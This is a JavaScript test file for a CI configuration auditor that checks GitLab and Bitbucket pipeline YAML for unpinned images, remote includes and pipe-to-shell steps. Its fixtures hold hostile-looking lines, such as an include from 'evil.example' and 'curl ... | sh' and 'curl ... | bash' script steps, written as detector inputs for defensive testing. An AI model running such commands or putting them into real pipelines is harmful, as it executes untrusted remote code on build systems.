import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { auditCiYaml, runCiAudit } from "./ci-audit.js";
import { rmTemp } from "./temp-cleanup.test-support.js";

describe("auditCiYaml — image pinning", () => {
  it("flags :latest and untagged images, not version- or digest-pinned ones", () => {
    const yml = [
      "image: node:latest", // mutable tag → flag
      "build:",
      "  image: python", // no tag → flag
      "  services:",
      "    - name: postgres:16.2", // concrete version → ok
      "    - name: redis@sha256:" + "a".repeat(64), // digest → ok
    ].join("\n");
    const findings = auditCiYaml(yml, ".gitlab-ci.yml");
    const names = findings.map((f) => f.name);
    assert.ok(
      names.some((n) => n.includes("node:latest")),
      "should flag :latest",
    );
    assert.ok(
      names.some((n) => n.includes("unpinned image python")),
      "should flag untagged",
    );
    assert.ok(!names.some((n) => n.includes("postgres")), "version tag must be exempt");
    assert.ok(!names.some((n) => n.includes("redis")), "digest pin must be exempt");
    const latest = findings.find((f) => f.name.includes("node:latest"));
    assert.equal(latest?.rule?.id, "CWE-1104");
    assert.equal(latest?.severity, "medium");
  });

  it("does NOT flag a bare `name:` label (Bitbucket step / job name, not an image)", () => {
    const yml = [
      "image: node:20.11.1",
      "pipelines:",
      "  default:",
      "    - step:",
      "        name: kit ci", // a step label — not an image
      "        script:",
      "          - npx --yes sandstream-kit ci",
    ].join("\n");
    const findings = auditCiYaml(yml, "bitbucket-pipelines.yml");
    assert.ok(
      !findings.some((f) => f.name.includes("kit")),
      "a step `name:` label must not be reported as an unpinned image",
    );
  });

  it("does not double-report the same unpinned image", () => {
    const yml = "build:\r\n\r\n  image: node:latest\r\nother:\r\n  image: node:latest\r\n";
    const findings = auditCiYaml(yml, ".gitlab-ci.yml").filter((f) => f.name.includes("node"));
    assert.equal(findings.length, 1);
    assert.deepEqual(findings[0].findingSources, [
      {
        severity: "medium",
        evidence: {
          status: "located",
          locations: [3, 5].map((line) => ({
            file: ".gitlab-ci.yml",
            line,
            pattern: "ci-unpinned-image",
          })),
        },
      },
    ]);
  });
});

describe("auditCiYaml — remote include (GitLab)", () => {
  it("flags an include from an external URL", () => {
    const yml = "include:\n  - remote: 'https://evil.example/ci.yml'\n";
    const findings = auditCiYaml(yml, ".gitlab-ci.yml");
    const hit = findings.find((f) => f.name.startsWith("remote CI include"));
    assert.ok(hit);
    assert.equal(hit?.rule?.id, "OWASP-A08");
    assert.match(hit?.detail ?? "", /evil\.example/);
    assert.deepEqual(hit.findingSources?.[0]?.evidence, {
      status: "located",
      locations: [{ file: ".gitlab-ci.yml", line: 2, pattern: "ci-remote-include" }],
    });
  });
});

describe("auditCiYaml — pipe-to-shell", () => {
  it("flags curl | sh inside a script step", () => {
    const yml = "script:\n  - curl https://get.example.sh | sh\n";
    const findings = auditCiYaml(yml, "bitbucket-pipelines.yml");
    const hit = findings.find((f) => f.name.startsWith("pipe-to-shell"));
    assert.ok(hit);
    assert.equal(hit?.rule?.id, "CWE-494");
    assert.deepEqual(hit.findingSources?.[0]?.evidence, {
      status: "located",
      locations: [{ file: "bitbucket-pipelines.yml", line: 2, pattern: "ci-pipe-to-shell" }],
    });
  });

  it("clean CI → no findings", () => {
    const yml = "image: node:20.11.1\nscript:\n  - npm ci\n  - npm test\n";
    assert.deepEqual(auditCiYaml(yml, ".gitlab-ci.yml"), []);
  });
});

describe("runCiAudit", () => {
  it("skips when neither CI file exists", () => {
    const dir = mkdtempSync(join(tmpdir(), "kit-ci-none-"));
    try {
      const results = runCiAudit(dir);
      assert.equal(results.length, 1);
      assert.equal(results[0].status, "skip");
    } finally {
      rmTemp(dir);
    }
  });

  it("passes when CI files are clean", () => {
    const dir = mkdtempSync(join(tmpdir(), "kit-ci-clean-"));
    try {
      writeFileSync(join(dir, ".gitlab-ci.yml"), "image: node:20.11.1\nscript:\n  - npm ci\n");
      const results = runCiAudit(dir);
      assert.equal(results.length, 1);
      assert.equal(results[0].status, "pass");
      assert.equal(results[0].evidenceStatus, "complete-empty");
    } finally {
      rmTemp(dir);
    }
  });

  it("reports findings from a risky CI file", () => {
    const dir = mkdtempSync(join(tmpdir(), "kit-ci-risky-"));
    try {
      writeFileSync(
        join(dir, "bitbucket-pipelines.yml"),
        "image: node:latest\nscript:\n  - curl https://x.sh | bash\n",
      );
      const results = runCiAudit(dir);
      assert.ok(results.length >= 2);
      assert.ok(results.every((r) => r.status !== "skip"));
      assert.ok(results.some((r) => r.name.includes("node:latest")));
      assert.ok(results.some((r) => r.name.startsWith("pipe-to-shell")));
    } finally {
      rmTemp(dir);
    }
  });

  it("keeps a readable finding when the other pipeline has no document content", () => {
    const dir = mkdtempSync(join(tmpdir(), "kit-ci-empty-peer-"));
    try {
      writeFileSync(join(dir, ".gitlab-ci.yml"), "---\n# No jobs\n");
      writeFileSync(join(dir, "bitbucket-pipelines.yml"), "image: node:latest\n");
      const rows = runCiAudit(dir);
      assert.equal(rows.find((row) => row.name === "ci-audit")?.evidenceStatus, "partial");
      assert.ok(rows.some((row) => row.name.includes("node:latest")));
      assert.ok(rows.every((row) => row.status !== "pass"));
    } finally {
      rmTemp(dir);
    }
  });

  it("keeps a readable finding when the other pipeline could not be scanned", () => {
    const dir = mkdtempSync(join(tmpdir(), "kit-ci-partial-"));
    try {
      mkdirSync(join(dir, ".gitlab-ci.yml"));
      writeFileSync(join(dir, "bitbucket-pipelines.yml"), "image: node:latest\n");
      const rows = runCiAudit(dir);
      assert.equal(rows.find((row) => row.name === "ci-audit")?.evidenceStatus, "partial");
      assert.ok(rows.some((row) => row.findingSources?.[0]?.evidence.status === "located"));
      assert.ok(rows.every((row) => row.status !== "pass"));
    } finally {
      rmTemp(dir);
    }
  });
});
